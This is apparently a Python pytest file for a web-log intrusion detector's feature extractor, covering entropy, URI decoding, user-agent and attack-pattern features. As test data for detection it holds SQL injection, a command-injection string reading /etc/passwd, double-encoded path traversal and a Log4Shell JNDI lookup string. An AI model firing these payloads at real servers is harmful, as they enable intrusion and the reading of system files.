"""
Tests for Step 3: per-request (stateless) feature extraction.

Three kinds of test:
  1. Each helper on hand-computed examples (entropy, decoding depth...).
  2. Each feature on a known log line.
  3. On the labelled sample: features must actually SEPARATE attacks from
     normal traffic. A feature that looks the same for both is useless.
"""

import math
from dataclasses import FrozenInstanceError
from statistics import mean

import pytest

from app.core.features.extractor import (
    FEATURE_NAMES,
    RequestFeatures,
    extract_request_features,
    file_extension,
    is_internal_ip,
    special_char_ratio,
)
from app.core.features.patterns import decode_uri_layers
from app.core.features.stats import shannon_entropy
from app.core.ingestion.parsers import parse_line

LINE = (
    '203.0.113.10 - - [05/Dec/2026:23:15:09 +0000] '
    '"GET /shop/products/item.PHP?category=shoes&page=2 HTTP/1.0" 404 12877 '
    '"https://shop.example.com/" "Mozilla/5.0 (Macintosh)"'
)


def features_for(line: str, **kwargs) -> RequestFeatures:
    entry = parse_line(line)
    assert entry is not None
    return extract_request_features(entry, **kwargs)


def line_with(uri="/", ua="Mozilla/5.0", referer="-", ip="203.0.113.10") -> str:
    return (f'{ip} - - [01/Dec/2026:10:00:00 +0000] "GET {uri} HTTP/1.1" '
            f'200 100 "{referer}" "{ua}"')


# ---- helpers ----------------------------------------------------------------

@pytest.mark.parametrize(
    "text, expected",
    [
        ("", 0.0),        # nothing: no uncertainty
        ("aaaa", 0.0),    # one symbol: perfectly predictable
        ("abab", 1.0),    # two symbols, equally likely: 1 bit each
        ("abcd", 2.0),    # four symbols, equally likely: 2 bits each
        ("aab", -(2/3 * math.log2(2/3) + 1/3 * math.log2(1/3))),  # ~0.918
    ],
)
def test_shannon_entropy(text, expected):
    assert shannon_entropy(text) == pytest.approx(expected)


@pytest.mark.parametrize(
    "raw, decoded, depth",
    [
        ("/plain", "/plain", 0),
        ("/s?q=running+shoes", "/s?q=running shoes", 0),  # '+' is not encoding
        ("/a?q=%27", "/a?q='", 1),
        ("/a?q=%2527", "/a?q='", 2),
        ("/a?q=%252527", "/a?q='", 3),
        ("/calc?q=1%2B1", "/calc?q=1+1", 1),   # an ENCODED '+' stays a '+'
    ],
)
def test_decode_uri_layers(raw, decoded, depth):
    assert decode_uri_layers(raw) == (decoded, depth)


@pytest.mark.parametrize(
    "path, ext",
    [
        ("/", ""),
        ("/about", ""),
        ("/index.PHP", ".php"),          # lowercased
        ("/archive.tar.gz", ".gz"),
        ("/a.b/c", ""),                  # dot in a DIRECTORY doesn't count
        ("/.env", ".env"),               # hidden file: the whole name matters
        ("/.htaccess", ".htaccess"),
        ("/.git/config", ""),
    ],
)
def test_file_extension(path, ext):
    assert file_extension(path) == ext


@pytest.mark.parametrize(
    "ip, internal",
    [
        ("10.0.0.5", True),
        ("172.16.4.1", True),
        ("192.168.1.20", True),
        ("127.0.0.1", True),
        ("::1", True),
        ("fd00::1", True),               # IPv6 private (ULA)
        ("8.8.8.8", False),
        ("192.0.2.77", False),           # documentation range: Python calls it
        ("203.0.113.10", False),         #   is_private, but it's NOT our network
        ("not-an-ip", False),
    ],
)
def test_is_internal_ip(ip, internal):
    assert is_internal_ip(ip) is internal


@pytest.mark.parametrize(
    "text, ratio",
    [
        ("", 0.0),
        ("/products/item-1_a.html", 0.0),   # / - _ . are normal in paths
        ("category=shoes&page=2", 0.0),      # = & are normal in queries
        ("q=<script>", 2 / 10),              # < >
        ("id=1' OR 1=1--", 1 / 14),          # only the quote; = - and space are 'safe'
    ],
)
def test_special_char_ratio(text, ratio):
    assert special_char_ratio(text) == pytest.approx(ratio)


# ---- every feature on one known line -----------------------------------------

def test_features_of_known_line():
    f = features_for(LINE, country_code="US")

    assert f.http_method == "GET"
    assert f.http_protocol == "HTTP/1.0"
    assert f.path_length == len("/shop/products/item.PHP")
    assert f.path_depth == 3
    assert f.file_extension == ".php"
    assert f.query_length == len("category=shoes&page=2")
    assert f.query_param_count == 2
    assert f.encoded_char_count == 0
    assert f.decode_depth == 0
    assert f.has_double_encoding is False
    assert f.status_code == 404
    assert f.status_class == "4xx"
    assert f.response_size == 12877
    assert f.hour_of_day == 23
    assert f.day_of_week == 5          # Monday=0, so Saturday=5
    assert f.ua_length == len("Mozilla/5.0 (Macintosh)")
    assert f.ua_missing is False
    assert f.is_known_bot is False
    assert f.is_known_scanner is False
    assert f.has_referer is True
    assert f.is_internal_ip is False
    assert f.country_code == "US"
    assert f.attack_pattern_count == 0
    assert f.has_header_attack is False


def test_root_path_has_depth_zero():
    assert features_for(line_with("/")).path_depth == 0


def test_query_param_count_ignores_empty_params():
    assert features_for(line_with("/a?x=1&&y=2&")).query_param_count == 2


def test_encoding_features():
    f = features_for(line_with("/a?f=%252e%252e%252f"))
    assert f.encoded_char_count == 3
    assert f.decode_depth == 2
    assert f.has_double_encoding is True


def test_attack_pattern_count_counts_families():
    # SQLi + command injection + path traversal
    f = features_for(line_with("/a?x=1'%20OR%201=1--&h=;cat%20/etc/passwd"))
    assert f.attack_pattern_count == 3


def test_header_attack_in_user_agent():
    assert features_for(line_with(ua="${jndi:ldap://e.example/a}")).has_header_attack


@pytest.mark.parametrize("ua, bot, scanner, missing", [
    ("Mozilla/5.0 (compatible; Googlebot/2.1)", True, False, False),
    ("Mozilla/5.0 (compatible; bingbot/2.0)", True, False, False),
    ("sqlmap/1.8", False, True, False),
    ("-", False, False, True),
    ("", False, False, True),
])
def test_user_agent_flags(ua, bot, scanner, missing):
    f = features_for(line_with(ua=ua))
    assert (f.is_known_bot, f.is_known_scanner, f.ua_missing) == (bot, scanner, missing)


def test_features_are_immutable():
    with pytest.raises(FrozenInstanceError):
        features_for(LINE).path_depth = 99


def test_feature_names_match_fields():
    assert FEATURE_NAMES[0] == "http_method"
    assert len(FEATURE_NAMES) == len(set(FEATURE_NAMES)) == 29


# ---- on the labelled sample: do the features separate the classes? --------

@pytest.fixture(scope="module")
def sample_features(labelled_lines):
    out = {"attack": [], "normal": []}
    for sample in labelled_lines:
        entry = parse_line(sample.text)
        if entry is not None and sample.label in out:
            out[sample.label].append((sample, extract_request_features(entry)))
    return out


def test_every_sample_line_gives_finite_numbers(sample_features):
    for group in sample_features.values():
        for sample, f in group:
            for name in FEATURE_NAMES:
                value = getattr(f, name)
                if isinstance(value, float):
                    assert math.isfinite(value), f"line {sample.line_no}: {name}={value}"


@pytest.mark.parametrize("feature", [
    "query_entropy", "query_special_char_ratio", "encoded_char_count",
    "attack_pattern_count",
])
def test_feature_is_higher_for_attacks(sample_features, feature):
    # Only the URL-based attacks: scanner/brute-force lines have clean URLs.
    url_attacks = [f for sample, f in sample_features["attack"]
                   if sample.category not in ("scanner", "brute_force", "log4shell")]
    normal = [f for _, f in sample_features["normal"]]
    assert mean(getattr(f, feature) for f in url_attacks) > \
           mean(getattr(f, feature) for f in normal)


def test_no_normal_line_has_attack_patterns(sample_features):
    assert all(f.attack_pattern_count == 0 for _, f in sample_features["normal"])


def test_scanner_lines_are_flagged(sample_features):
    scanners = [f for sample, f in sample_features["attack"] if sample.category == "scanner"]
    assert scanners and all(f.is_known_scanner for f in scanners)
    # and they probe hidden files / admin pages: .env shows up as an extension
    assert ".env" in {f.file_extension for f in scanners}


def test_entropy_of_one_symbol_is_not_negative_zero():
    # -0.0 == 0.0 is True, so the test must check the SIGN explicitly.
    assert math.copysign(1.0, shannon_entropy("aaaa")) == 1.0
